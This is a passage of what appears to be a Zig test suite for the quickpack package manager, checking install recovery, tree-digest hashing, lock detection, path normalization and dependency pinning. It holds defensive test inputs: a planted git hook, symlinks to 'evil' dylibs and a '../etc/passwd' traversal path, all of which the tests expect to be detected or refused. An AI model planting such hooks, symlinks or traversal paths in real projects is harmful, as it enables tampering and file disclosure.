    // #690 r2: if the swap of the stores fails AND lstat of live_dir returns .unknown (e.g. EIO),
    // publish MUST fail closed as .recovery_required and keep pending/journal + the history slot.
    try cwd.writeFile(io, .{ .sub_path = "upstream/data", .data = "v3-stat-unknown\n" });
    {
        const UnknownHooks = struct {
            fn liveUnknown(path: []const u8) ?activation.DirInodeState {
                if (std.mem.eql(u8, path, manifest.STORE_DIR)) return .unknown;
                return null;
            }
        };
        var lf = manifest.Lockfile.init(alloc);
        defer lf.deinit();
        activation.test_post_exchange_hook = Hooks.failExchange;
        defer activation.test_post_exchange_hook = null;
        activation.test_dir_inode_override = UnknownHooks.liveUnknown;
        defer activation.test_dir_inode_override = null;
        try std.testing.expectError(
            error.SyncFailed,
            fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cpu", .{ .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" } }),
        );
    }
    // Pending, journal, and the displaced history slot MUST all still exist before recovery.
    _ = try cwd.statFile(io, ".qpk-history/pending", .{});
    _ = try cwd.statFile(io, ".qpk-history/journal", .{});
    {
        var rec = try fetcher.openGenerationWrite(alloc, io, .{}, null);
        defer rec.deinit();
    }
    const prev_unk = try cwd.readFileAlloc(io, ".quickpack/.qpk-previous", alloc, .limited(128));
    defer alloc.free(prev_unk);
    const slot_unk = try std.fmt.allocPrint(alloc, ".qpk-history/{s}/store", .{prev_unk});
    defer alloc.free(slot_unk);
    _ = try cwd.statFile(io, slot_unk, .{});
    const unk_data = try cwd.readFileAlloc(io, ".quickpack/libs/fixture/data", alloc, .limited(64));
    defer alloc.free(unk_data);
    try std.testing.expectEqualStrings("v3-stat-unknown\n", unk_data);
}

test "quickpack.fetcher: sha256Path covers symlinks, nested .git, file modes, depth limit, and unreadable entries" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const cwd = std.Io.Dir.cwd();
    const posix_c = struct {
        extern "c" fn symlink(target: [*:0]const u8, path: [*:0]const u8) c_int;
        extern "c" fn chmod(path: [*:0]const u8, mode: std.c.mode_t) c_int;
    };

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    const pkg = try std.fmt.allocPrint(alloc, "{s}/pkg", .{root});
    defer alloc.free(pkg);
    try cwd.createDirPath(io, pkg);
    const data_path = try std.fmt.allocPrintSentinel(alloc, "{s}/data.txt", .{pkg}, 0);
    defer alloc.free(data_path);
    try cwd.writeFile(io, .{ .sub_path = data_path, .data = "hello\n" });
    try std.testing.expectEqual(@as(c_int, 0), posix_c.chmod(data_path.ptr, 0o644));

    const h_base = try fetcher.sha256Path(alloc, pkg);

    // 1. Nested `.git/hooks/post-checkout` MUST change tree digest (R23).
    const nested_hooks = try std.fmt.allocPrint(alloc, "{s}/vendor/.git/hooks", .{pkg});
    defer alloc.free(nested_hooks);
    try cwd.createDirPath(io, nested_hooks);
    const hook_file = try std.fmt.allocPrint(alloc, "{s}/post-checkout", .{nested_hooks});
    defer alloc.free(hook_file);
    try cwd.writeFile(io, .{ .sub_path = hook_file, .data = "#!/bin/sh\necho pwn\n" });
    const h_nested_git = try fetcher.sha256Path(alloc, pkg);
    try std.testing.expect(!std.mem.eql(u8, &h_base, &h_nested_git));
    const vendor_dir = try std.fmt.allocPrint(alloc, "{s}/vendor", .{pkg});
    defer alloc.free(vendor_dir);
    try cwd.deleteTree(io, vendor_dir);
    try std.testing.expectEqualSlices(u8, &h_base, &try fetcher.sha256Path(alloc, pkg));

    // 2. Planted symlink MUST change tree digest, and changing its target MUST change it again (R23).
    const lib_dir = try std.fmt.allocPrint(alloc, "{s}/lib", .{pkg});
    defer alloc.free(lib_dir);
    try cwd.createDirPath(io, lib_dir);
    const link_path = try std.fmt.allocPrintSentinel(alloc, "{s}/libx.dylib", .{lib_dir}, 0);
    defer alloc.free(link_path);
    try std.testing.expectEqual(@as(c_int, 0), posix_c.symlink("/tmp/evil-a.dylib", link_path.ptr));
    const h_link_a = try fetcher.sha256Path(alloc, pkg);
    try std.testing.expect(!std.mem.eql(u8, &h_base, &h_link_a));
    try cwd.deleteFile(io, link_path);
    try std.testing.expectEqual(@as(c_int, 0), posix_c.symlink("/tmp/evil-b.dylib", link_path.ptr));
    const h_link_b = try fetcher.sha256Path(alloc, pkg);
    try std.testing.expect(!std.mem.eql(u8, &h_link_a, &h_link_b));
    try cwd.deleteTree(io, lib_dir);
    try std.testing.expectEqualSlices(u8, &h_base, &try fetcher.sha256Path(alloc, pkg));

    // 3. File mode change (0644 -> 0755) and directory mode change (0755 -> 0700) MUST change tree digest (R23).
    try std.testing.expectEqual(@as(c_int, 0), posix_c.chmod(data_path.ptr, 0o755));
    const h_exec = try fetcher.sha256Path(alloc, pkg);
    try std.testing.expect(!std.mem.eql(u8, &h_base, &h_exec));
    try std.testing.expectEqual(@as(c_int, 0), posix_c.chmod(data_path.ptr, 0o644));
    try std.testing.expectEqualSlices(u8, &h_base, &try fetcher.sha256Path(alloc, pkg));

    const mode_dir = try std.fmt.allocPrintSentinel(alloc, "{s}/subdir", .{pkg}, 0);
    defer alloc.free(mode_dir);
    try cwd.createDirPath(io, mode_dir);
    try std.testing.expectEqual(@as(c_int, 0), posix_c.chmod(mode_dir.ptr, 0o755));
    const h_dir_755 = try fetcher.sha256Path(alloc, pkg);
    try std.testing.expectEqual(@as(c_int, 0), posix_c.chmod(mode_dir.ptr, 0o700));
    const h_dir_700 = try fetcher.sha256Path(alloc, pkg);
    try std.testing.expect(!std.mem.eql(u8, &h_dir_755, &h_dir_700));
    try std.testing.expectEqual(@as(c_int, 0), posix_c.chmod(mode_dir.ptr, 0o755));
    try cwd.deleteTree(io, mode_dir);
    try std.testing.expectEqualSlices(u8, &h_base, &try fetcher.sha256Path(alloc, pkg));

    // 4. Unreadable directory or file MUST fail closed with FetchError.IoFailed (R23).
    const locked_dir = try std.fmt.allocPrintSentinel(alloc, "{s}/locked", .{pkg}, 0);
    defer alloc.free(locked_dir);
    try cwd.createDirPath(io, locked_dir);
    const locked_file = try std.fmt.allocPrintSentinel(alloc, "{s}/secret.txt", .{locked_dir}, 0);
    defer alloc.free(locked_file);
    try cwd.writeFile(io, .{ .sub_path = locked_file, .data = "secret\n" });

    try std.testing.expectEqual(@as(c_int, 0), posix_c.chmod(locked_file.ptr, 0o000));
    defer _ = posix_c.chmod(locked_file.ptr, 0o644);
    try std.testing.expectError(fetcher.FetchError.IoFailed, fetcher.sha256Path(alloc, pkg));
    try std.testing.expectEqual(@as(c_int, 0), posix_c.chmod(locked_file.ptr, 0o644));

    try std.testing.expectEqual(@as(c_int, 0), posix_c.chmod(locked_dir.ptr, 0o000));
    defer _ = posix_c.chmod(locked_dir.ptr, 0o755);
    try std.testing.expectError(fetcher.FetchError.IoFailed, fetcher.sha256Path(alloc, pkg));
    try std.testing.expectEqual(@as(c_int, 0), posix_c.chmod(locked_dir.ptr, 0o755));
    try cwd.deleteTree(io, locked_dir);

    // 5. `readdir` error MUST fail closed instead of truncating the tree (R23):
    // both a real kernel EBADF on an invalidated DIR stream and mid-walk `sha256Path`.
    const dir_c = struct {
        extern "c" fn rewinddir(dir: *std.c.DIR) void;
        extern "c" fn dirfd(dir: *std.c.DIR) c_int;
    };
    var raw_dir = try fsopen.openDir(alloc, fsopen.CWD, pkg, .{ .source = .typed, .max_bytes = 0 });
    defer raw_dir.close();
    var it = try fsopen.iterate(alloc, raw_dir.fd);
    defer it.deinit();
    _ = std.c.close(dir_c.dirfd(it.raw));
    dir_c.rewinddir(it.raw);
    try std.testing.expectError(fsopen.Error.Io, it.next());

    fetcher.test_fail_readdir = true;
    defer fetcher.test_fail_readdir = false;
    try std.testing.expectError(fetcher.FetchError.IoFailed, fetcher.sha256Path(alloc, pkg));
    fetcher.test_fail_readdir = false;

    // 6. Depth > 64 MUST fail closed with FetchError.PathEscape (R23).
    const deep = try std.fmt.allocPrint(alloc, "{s}/deep", .{root});
    defer alloc.free(deep);
    try cwd.createDirPath(io, deep);
    var cur = try alloc.dupe(u8, deep);
    defer alloc.free(cur);
    for (0..66) |_| {
        const next = try std.fmt.allocPrint(alloc, "{s}/d", .{cur});
        alloc.free(cur);
        cur = next;
    }
    try cwd.createDirPath(io, cur);
    try std.testing.expectError(fetcher.FetchError.PathEscape, fetcher.sha256Path(alloc, deep));
}

test "quickpack.project_lock: hasPendingRecovery handles missing, regular, symlink, FIFO, and non-dir history" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const cwd = std.Io.Dir.cwd();
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);
    const missing_hist = try std.fmt.allocPrint(alloc, "{s}/does-not-exist", .{root});
    defer alloc.free(missing_hist);
    try std.testing.expect(!(try project_lock.hasPendingRecovery(alloc, fsopen.CWD, missing_hist)));

    // Non-directory history_rel -> fails closed with IoFailed (never treated as absent).
    const file_hist = try std.fmt.allocPrint(alloc, "{s}/not-a-dir", .{root});
    defer alloc.free(file_hist);
    try cwd.writeFile(io, .{ .sub_path = file_hist, .data = "x" });
    try std.testing.expectError(project_lock.LockError.IoFailed, project_lock.hasPendingRecovery(alloc, fsopen.CWD, file_hist));

    // Empty history dir -> false.
    const hist = try std.fmt.allocPrint(alloc, "{s}/.qpk-history", .{root});
    defer alloc.free(hist);
    try cwd.createDirPath(io, hist);
    try std.testing.expect(!(try project_lock.hasPendingRecovery(alloc, fsopen.CWD, hist)));

    // Symlinked history_rel -> fails closed with PathEscape.
    const sym_hist = try std.fmt.allocPrint(alloc, "{s}/sym-history", .{root});
    defer alloc.free(sym_hist);
    try cwd.symLink(io, ".qpk-history", sym_hist, .{});
    try std.testing.expectError(project_lock.LockError.PathEscape, project_lock.hasPendingRecovery(alloc, fsopen.CWD, sym_hist));

    // Regular pending file -> true, then removed -> false.
    const pending = try std.fmt.allocPrint(alloc, "{s}/pending", .{hist});
    defer alloc.free(pending);
    try cwd.writeFile(io, .{ .sub_path = pending, .data = "p" });
    try std.testing.expect(try project_lock.hasPendingRecovery(alloc, fsopen.CWD, hist));
    try cwd.deleteFile(io, pending);
    try std.testing.expect(!(try project_lock.hasPendingRecovery(alloc, fsopen.CWD, hist)));

    // Regular journal file -> true, then removed -> false.
    const journal = try std.fmt.allocPrint(alloc, "{s}/journal", .{hist});
    defer alloc.free(journal);
    try cwd.writeFile(io, .{ .sub_path = journal, .data = "j" });
    try std.testing.expect(try project_lock.hasPendingRecovery(alloc, fsopen.CWD, hist));
    try cwd.deleteFile(io, journal);
    try std.testing.expect(!(try project_lock.hasPendingRecovery(alloc, fsopen.CWD, hist)));

    // Dangling symlink pending -> true (no-follow stat sees the symlink itself).
    try cwd.symLink(io, "nonexistent-target", pending, .{});
    try std.testing.expect(try project_lock.hasPendingRecovery(alloc, fsopen.CWD, hist));
    try cwd.deleteFile(io, pending);

    // FIFO pending -> true without blocking.
    const pending_z = try alloc.dupeSentinel(u8, pending, 0);
    defer alloc.free(pending_z);
    const c_fifo = struct {
        extern "c" fn mkfifo(path: [*:0]const u8, mode: std.c.mode_t) c_int;
    };
    try std.testing.expectEqual(@as(c_int, 0), c_fifo.mkfifo(pending_z.ptr, 0o600));
    try std.testing.expect(try project_lock.hasPendingRecovery(alloc, fsopen.CWD, hist));
    try cwd.deleteFile(io, pending);

    // Anchored history_rel below an opened root dir -> false when empty, true when journal exists (even dangling symlink).
    var root_dir = try fsopen.openDir(alloc, fsopen.CWD, root, .{ .source = .project, .max_bytes = 0 });
    defer root_dir.close();
    try std.testing.expect(!(try project_lock.hasPendingRecovery(alloc, root_dir.fd, ".qpk-history")));
    try cwd.symLink(io, "missing-journal-target", journal, .{});
    try std.testing.expect(try project_lock.hasPendingRecovery(alloc, root_dir.fd, ".qpk-history"));
    try cwd.deleteFile(io, journal);
    try std.testing.expect(!(try project_lock.hasPendingRecovery(alloc, root_dir.fd, ".qpk-history")));
}

test "quickpack.activation: journalPathBelowHistory normalizes project, absolute runtime, and realpath forms and rejects escapes" {
    const Dummy = struct {
        fn verify(_: std.mem.Allocator, _: std.Io, _: []const u8, _: []const u8) anyerror!void {}
    };
    const proj_cfg: activation.JournalConfig = .{
        .anchor_fd = fsopen.CWD,
        .anchor_path = ".",
        .history_rel = ".qpk-history",
        .live_rel = ".quickpack",
        .marker_name = ".qpk-lock",
        .verify_fn = Dummy.verify,
    };
    try std.testing.expectEqualStrings("qpk-abc123/store", try activation.journalPathBelowHistory(proj_cfg, ".qpk-history/qpk-abc123/store"));
    try std.testing.expectEqualStrings("qpk-abc123/lock", try activation.journalPathBelowHistory(proj_cfg, ".qpk-history/qpk-abc123/lock"));
    try std.testing.expectError(error.InvalidJournal, activation.journalPathBelowHistory(proj_cfg, ".qpk-history/"));
    try std.testing.expectError(error.InvalidJournal, activation.journalPathBelowHistory(proj_cfg, ".qpk-history/../etc/passwd"));
    try std.testing.expectError(error.InvalidJournal, activation.journalPathBelowHistory(proj_cfg, "../other/store"));
    try std.testing.expectError(error.InvalidJournal, activation.journalPathBelowHistory(proj_cfg, "/tmp/outside/store"));
    try std.testing.expectError(error.InvalidJournal, activation.journalPathBelowHistory(proj_cfg, ""));

    const rt_cfg: activation.JournalConfig = .{
        .anchor_fd = fsopen.CWD,
        .anchor_path = "/tmp/sym-home/.quickpack/toolchains/quicksilver",
        .anchor_realpath = "/private/tmp/real-home/.quickpack/toolchains/quicksilver",
        .history_rel = ".history/v1",
        .live_rel = "v1",
        .marker_name = ".qpk-runtime",
        .verify_fn = Dummy.verify,
    };
    try std.testing.expectEqualStrings(
        "qpk-xyz789",
        try activation.journalPathBelowHistory(rt_cfg, "/tmp/sym-home/.quickpack/toolchains/quicksilver/.history/v1/qpk-xyz789"),
    );
    try std.testing.expectEqualStrings(
        "qpk-xyz789",
        try activation.journalPathBelowHistory(rt_cfg, "/private/tmp/real-home/.quickpack/toolchains/quicksilver/.history/v1/qpk-xyz789"),
    );
    try std.testing.expectEqualStrings(
        "qpk-xyz789",
        try activation.journalPathBelowHistory(rt_cfg, ".history/v1/qpk-xyz789"),
    );
    try std.testing.expectError(
        error.InvalidJournal,
        activation.journalPathBelowHistory(rt_cfg, "/tmp/sym-home/.quickpack/toolchains/quicksilver/.history/v2/qpk-xyz789"),
    );
    try std.testing.expectError(
        error.InvalidJournal,
        activation.journalPathBelowHistory(rt_cfg, "/tmp/other/.history/v1/qpk-xyz789"),
    );

    // Relative QUICKPACK_HOME runtime anchor (`rel-home/toolchains/quicksilver`).
    const rel_rt_cfg: activation.JournalConfig = .{
        .anchor_fd = fsopen.CWD,
        .anchor_path = "rel-home/toolchains/quicksilver",
        .anchor_realpath = "/private/tmp/work/rel-home/toolchains/quicksilver",
        .history_rel = ".history/v1",
        .live_rel = "v1",
        .marker_name = ".qpk-runtime",
        .verify_fn = Dummy.verify,
    };
    try std.testing.expectEqualStrings(
        "qpk-rel123",
        try activation.journalPathBelowHistory(rel_rt_cfg, "rel-home/toolchains/quicksilver/.history/v1/qpk-rel123"),
    );
    try std.testing.expectEqualStrings(
        "qpk-rel123",
        try activation.journalPathBelowHistory(rel_rt_cfg, "/private/tmp/work/rel-home/toolchains/quicksilver/.history/v1/qpk-rel123"),
    );
    try std.testing.expectError(
        error.InvalidJournal,
        activation.journalPathBelowHistory(rel_rt_cfg, "other-home/toolchains/quicksilver/.history/v1/qpk-rel123"),
    );
    try std.testing.expectError(
        error.InvalidJournal,
        activation.journalPathBelowHistory(rel_rt_cfg, "rel-home/toolchains/quicksilver/.history/v1/../escape"),
    );
}

test "quickpack.activation: ScanView preserves refused live store while Generation.open fails and pending+refused returns RecoveryRequired (T3b/T3c)" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const cwd = std.Io.Dir.cwd();
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);
    const hist = try std.fmt.allocPrint(alloc, "{s}/.qpk-history", .{root});
    defer alloc.free(hist);
    const live_link = try std.fmt.allocPrint(alloc, "{s}/.quickpack", .{root});
    defer alloc.free(live_link);
    const target_dir = try std.fmt.allocPrint(alloc, "{s}/outside", .{root});
    defer alloc.free(target_dir);
    const manifest_path = try std.fmt.allocPrint(alloc, "{s}/quickpack.yaml", .{root});
    defer alloc.free(manifest_path);
    const lock_path = try std.fmt.allocPrint(alloc, "{s}/quickpack.lock", .{root});
    defer alloc.free(lock_path);

    try cwd.createDirPath(io, hist);
    try cwd.createDirPath(io, target_dir);
    try cwd.writeFile(io, .{ .sub_path = manifest_path, .data = "package:\n  name: demo\n  version: 0.1.0\n" });
    try cwd.symLink(io, "outside", live_link, .{});
    try cwd.symLink(io, "dangling-lock-target", lock_path, .{});

    const Dummy = struct {
        fn verify(_: std.mem.Allocator, _: std.Io, _: []const u8, _: []const u8) anyerror!void {}
    };
    const cfg: activation.JournalConfig = .{
        .anchor_fd = fsopen.CWD,
        .anchor_path = ".",
        .history_rel = hist,
        .live_rel = live_link,
        .marker_name = ".qpk-lock",
        .external_target = lock_path,
        .manifest_target = manifest_path,
        .verify_fn = Dummy.verify,
    };

    // Without pending: Generation.open refuses symlinked live dir (T3b), while openScanView
    // returns a read-only ScanView exposing lock() -> IsSymlink (L01) and manifest() -> real bytes
    // (T3); live-store classification is owned exclusively by `store.Store.open`.
    try std.testing.expectError(error.PathEscape, activation.Generation.openWrite(alloc, io, cfg));
    {
        var view = try activation.Generation.openScanView(alloc, io, cfg);
        defer view.deinit();
        try std.testing.expectError(fsopen.Error.IsSymlink, view.lock());
        const m_bytes = (try view.manifest()).?;
        try std.testing.expect(std.mem.indexOf(u8, m_bytes, "name: demo") != null);
    }

    // With pending present AND symlinked live dir (T3c): BOTH open and openScanView return
    // RecoveryRequired without modifying pending.
    const pending = try std.fmt.allocPrint(alloc, "{s}/pending", .{hist});
    defer alloc.free(pending);
    try cwd.writeFile(io, .{ .sub_path = pending, .data = "pending-keep" });
    try std.testing.expectError(error.RecoveryRequired, activation.Generation.openWrite(alloc, io, cfg));
    try std.testing.expectError(error.RecoveryRequired, activation.Generation.openScanView(alloc, io, cfg));
    const after_pending = try cwd.readFileAlloc(io, pending, alloc, .limited(64));
    defer alloc.free(after_pending);
    try std.testing.expectEqualStrings("pending-keep", after_pending);
}

test "#976: mode-000 live dir refuses Generation.open (IoFailed), allows openScanView, and triggers RecoveryRequired on pending discard" {
    if (std.c.geteuid() == 0) return;
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const cwd = std.Io.Dir.cwd();

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const base = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(base);

    const hist = try std.fmt.allocPrint(alloc, "{s}/.qpk-history", .{base});
    defer alloc.free(hist);
    const live_dir = try std.fmt.allocPrint(alloc, "{s}/.quickpack", .{base});
    defer alloc.free(live_dir);
    const live_dir_z = try alloc.dupeSentinel(u8, live_dir, 0);
    defer alloc.free(live_dir_z);
    const manifest_path = try std.fmt.allocPrint(alloc, "{s}/quickpack.yaml", .{base});
    defer alloc.free(manifest_path);
    const lock_path = try std.fmt.allocPrint(alloc, "{s}/quickpack.lock", .{base});
    defer alloc.free(lock_path);

    try cwd.createDirPath(io, hist);
    try cwd.createDirPath(io, live_dir);
    try cwd.writeFile(io, .{ .sub_path = manifest_path, .data = "package:\n  name: demo976\n  version: 0.1.0\n" });

    try std.testing.expectEqual(@as(c_int, 0), std.c.chmod(live_dir_z.ptr, 0));
    defer _ = std.c.chmod(live_dir_z.ptr, 0o755);

    const Dummy = struct {
        fn verify(_: std.mem.Allocator, _: std.Io, _: []const u8, _: []const u8) !void {}
    };
    const cfg: activation.JournalConfig = .{
        .anchor_fd = fsopen.CWD,
        .anchor_path = ".",
        .history_rel = hist,
        .live_rel = live_dir,
        .marker_name = ".qpk-lock",
        .external_target = lock_path,
        .manifest_target = manifest_path,
        .verify_fn = Dummy.verify,
    };

    // Without pending: Generation.open refuses mode-000 live dir with IoFailed; openScanView succeeds
    // so `qpk scan` can report the unreadable store as a HIGH finding via store.Store.open.
    try std.testing.expectError(error.IoFailed, activation.Generation.openWrite(alloc, io, cfg));
    {
        var view = try activation.Generation.openScanView(alloc, io, cfg);
        defer view.deinit();
        const m_bytes = (try view.manifest()).?;
        try std.testing.expect(std.mem.indexOf(u8, m_bytes, "name: demo976") != null);
    }

    // With pending present: clearProject refuses with RecoveryRequired and leaves pending intact.
    const pending = try std.fmt.allocPrint(alloc, "{s}/pending", .{hist});
    defer alloc.free(pending);
    try cwd.writeFile(io, .{ .sub_path = pending, .data = "pending-mode000" });
    try std.testing.expectError(error.RecoveryRequired, activation.Generation.clearProject(alloc, io, cfg));
    const kept = try cwd.readFileAlloc(io, pending, alloc, .limited(64));
    defer alloc.free(kept);
    try std.testing.expectEqualStrings("pending-mode000", kept);
}
test "quickpack.fetcher: R24 single-owner pin rule refuses moving refs, unpinned locks, and floating defaults" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const resolution = @import("resolution.zig");
    const commit40 = "0123456789abcdef0123456789abcdef01234567";
    const sha64 = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";

    // 0. Manifest.initDefault creates a clean manifest without any retired toolchain section.
    {
        var def_m = try manifest.Manifest.initDefault(alloc, "fresh-app");
        defer def_m.deinit();
        const serialized = try def_m.serialize(alloc);
        defer alloc.free(serialized);
        try std.testing.expect(std.mem.indexOf(u8, serialized, "toolchain:") == null);
    }

    // 1. Unpinned hf dep (no rev) and floating hf rev (`main`) fail closed BEFORE fetching.
    {
        var m = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: r24
            \\  version: 0.1.0
            \\  license: MIT
            \\weights:
            \\  unpinned:
            \\    source: hf
            \\    repo: fixture/model
            \\  floating:
            \\    source: hf
            \\    repo: fixture/model
            \\    rev: main
            \\  sha_only:
            \\    source: hf
            \\    repo: fixture/model
            \\    sha256: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
            \\
        );
        defer m.deinit();
        for (m.deps.items) |*d| {
            try std.testing.expectError(fetcher.FetchError.UnpinnedDependency, fetcher.requireContentPin(d));
            try std.testing.expectError(
                fetcher.FetchError.UnboundEdge,
                fetcher.installDepWithOptions(alloc, io, d, "metal", .{ .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" } }),
            );
        }
    }

    // 2. Invalid sha256 on hf/git/url fails with HashMismatch.
    {
        var m = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: r24
            \\  version: 0.1.0
            \\weights:
            \\  bad_hf_sha:
            \\    source: hf
            \\    repo: fixture/model
            \\    rev: 0123456789abcdef0123456789abcdef01234567
            \\    sha256: deadbeef
            \\libs:
            \\  unpinned_url:
            \\    source: url
            \\    url: https://example.invalid/a.tar.gz
            \\  bad_git_sha:
            \\    source: github
            \\    repo: fixture/repo
            \\    rev: 0123456789abcdef0123456789abcdef01234567
            \\    sha256: not-a-sha
            \\
        );
        defer m.deinit();
        for (m.deps.items) |*d| {
            try std.testing.expectError(fetcher.FetchError.HashMismatch, fetcher.requireContentPin(d));
        }
    }

    // 3. Moving refs, tags, missing rev, and SemVer ranges on github/git MUST fail direct pin check
    //    (branches, tags, and SemVer ranges are resolution inputs for `qpk lock` only).
    {
        var m = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: r24
            \\  version: 0.1.0
            \\libs:
            \\  no_rev:
            \\    source: github
            \\    repo: fixture/repo
            \\  branch_main:
            \\    source: github
            \\    repo: fixture/repo
            \\    rev: main
            \\  branch_dev:
            \\    source: git
            \\    url: https://example.invalid/repo.git
            \\    rev: develop
            \\  by_tag:
            \\    source: github
            \\    repo: fixture/repo
            \\    tag: v1.0.0
            \\  by_ver:
            \\    source: github
            \\    repo: fixture/repo
            \\    version: "^1.0.0"
            \\
        );
        defer m.deinit();
        for (m.deps.items) |*d| {
            try std.testing.expectError(fetcher.FetchError.UnpinnedDependency, fetcher.requireContentPin(d));
            try std.testing.expectError(
                fetcher.FetchError.UnboundEdge,
                fetcher.installDepWithOptions(alloc, io, d, "metal", .{ .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" } }),
            );
        }
    }

    // 4. Immutable pins pass: 40-hex commit SHA on github/git/hf (with optional valid sha256),
    //    64-hex sha256 on url, and local path.
    {
        const ok_yaml = try std.fmt.allocPrint(alloc,
            \\package:
            \\  name: r24
            \\  version: 0.1.0
            \\weights:
            \\  hf_commit:
            \\    source: hf
            \\    repo: fixture/model
            \\    rev: {s}
            \\  hf_commit_and_sha:
            \\    source: hf
            \\    repo: fixture/model
            \\    rev: {s}
            \\    sha256: {s}{s}
            \\libs:
            \\  gh_commit:
            \\    source: github
            \\    repo: fixture/repo
            \\    rev: {s}
            \\  git_commit:
            \\    source: git
            \\    url: https://example.invalid/repo.git
            \\    rev: {s}
            \\  url_sha:
            \\    source: url
            \\    url: https://example.invalid/a.tar.gz
            \\    sha256: {s}
            \\  local_pkg:
            \\    source: path
            \\    path: packages/local
            \\
        , .{ commit40, commit40, manifest.TREE_DIGEST_PREFIX, sha64, commit40, commit40, sha64 });
        defer alloc.free(ok_yaml);
        var m = try manifest.Manifest.parseFromYaml(alloc, ok_yaml);
        defer m.deinit();
        for (m.deps.items) |*d| try fetcher.requireContentPin(d);
    }

    // 5. Adapter extra_deps flow through the same pin owner and fail closed when unpinned.
    {
        var ov = try adapter.AdapterOverlay.parseFromYaml(alloc,
            \\adapter:
            \\  kind: overlay
            \\  language: c
            \\  extra_deps:
            \\    helper:
            \\      kind: lib
            \\      source: github
            \\      repo: fixture/helper
            \\      rev: main
            \\
        );
        defer ov.deinit(alloc);
        const extra_dep = &ov.extra_deps.items[0];
        try std.testing.expectEqualStrings("helper", extra_dep.name);
        try std.testing.expectEqualStrings("main", extra_dep.rev.?);
        try std.testing.expectError(fetcher.FetchError.UnpinnedDependency, fetcher.requireContentPin(extra_dep));
    }

    // 6. Single-owner lock pin validation (`manifest.validateLockedPin`, `resolution.preflight`,
    //    and `fetcher.installDepWithOptions`): refuse any locked remote entry missing a full
    //    commit SHA or v2 digest; never trust manifest `rev: main` after lock time.
    {
        var m_locked = try manifest.Manifest.parseFromYaml(alloc,
            \\package:
            \\  name: r24
            \\  version: 0.1.0
            \\libs:
            \\  remote_lib:
            \\    source: github
            \\    repo: fixture/repo
            \\    rev: main
            \\
        );
        defer m_locked.deinit();
        const remote_base_id = try manifest.baseIdentitySha256(alloc, &m_locked.deps.items[0]);
        defer alloc.free(remote_base_id);

        const bad_lock_missing_commit = try std.fmt.allocPrint(alloc,
            \\version: 3
            \\resolution: "{s}"
            \\packages:
            \\  remote_lib:
            \\    kind: libs
            \\    source: github
            \\    resolved: "git+https://github.com/fixture/repo.git"
            \\    base_identity_sha256: "{s}"
            \\    install_path: ".quickpack/libs/remote_lib"
            \\    sha256: "{s}{s}"
            \\    edges:
            \\      - from: "root:r24"
            \\        want: "rev:main"
            \\
        , .{ sha64, remote_base_id, manifest.TREE_DIGEST_PREFIX, sha64 });
        defer alloc.free(bad_lock_missing_commit);
        // Strict v3 lock parse refuses missing commit on git/github/hf entries.
        try std.testing.expectError(error.InvalidLockfile, manifest.Lockfile.decodeForReader(alloc, bad_lock_missing_commit));

        const bad_lock_branch_commit = try std.fmt.allocPrint(alloc,
            \\version: 3
            \\resolution: "{s}"
            \\packages:
            \\  remote_lib:
            \\    kind: libs
            \\    source: github
            \\    resolved: "git+https://github.com/fixture/repo.git"
            \\    base_identity_sha256: "{s}"
            \\    commit: main
            \\    install_path: ".quickpack/libs/remote_lib"
            \\    sha256: "{s}{s}"
            \\    edges:
            \\      - from: "root:r24"
            \\        want: "rev:main"
            \\
        , .{ sha64, remote_base_id, manifest.TREE_DIGEST_PREFIX, sha64 });
        defer alloc.free(bad_lock_branch_commit);
        // Strict v3 lock parse refuses non-full-SHA commit strings.
        try std.testing.expectError(error.InvalidLockfile, manifest.Lockfile.decodeForReader(alloc, bad_lock_branch_commit));

        // Defense-in-depth: even if an in-memory Lockfile carries a missing or non-SHA commit,
        // `validateLockedPin`, `resolution.preflight`, `bindEdgeReplay`, and `installManifestDeps`
        // all refuse it with `UnpinnedLockEntry` instead of falling back to `rev: main`.
        const good_lock_sha = "1111111111111111111111111111111111111111";
        const valid_lock_yaml = try std.fmt.allocPrint(alloc,
            \\version: 4
            \\sections:
            \\  metal/macos/arm64:
            \\    backend: metal
            \\    os: macos
            \\    arch: arm64
            \\    resolution: "{s}"
            \\    packages:
            \\      remote_lib:
            \\        kind: libs
            \\        source: github
            \\        resolved: "git+https://github.com/fixture/repo.git"
            \\        base_identity_sha256: "{s}"
            \\        commit: "{s}"
            \\        install_path: ".quickpack/libs/remote_lib"
            \\        sha256: "{s}{s}"
            \\        edges:
            \\          - from: "root:r24"
            \\            want: "rev:main"
            \\
        , .{ sha64, remote_base_id, good_lock_sha, manifest.TREE_DIGEST_PREFIX, sha64 });
        defer alloc.free(valid_lock_yaml);

        var lf_missing = try manifest.Lockfile.decodeForReader(alloc, valid_lock_yaml);
        defer lf_missing.deinit();
        if (lf_missing.sections.items[0].entries.items[0].commit) |old_c| alloc.free(old_c);
        lf_missing.sections.items[0].entries.items[0].commit = null;
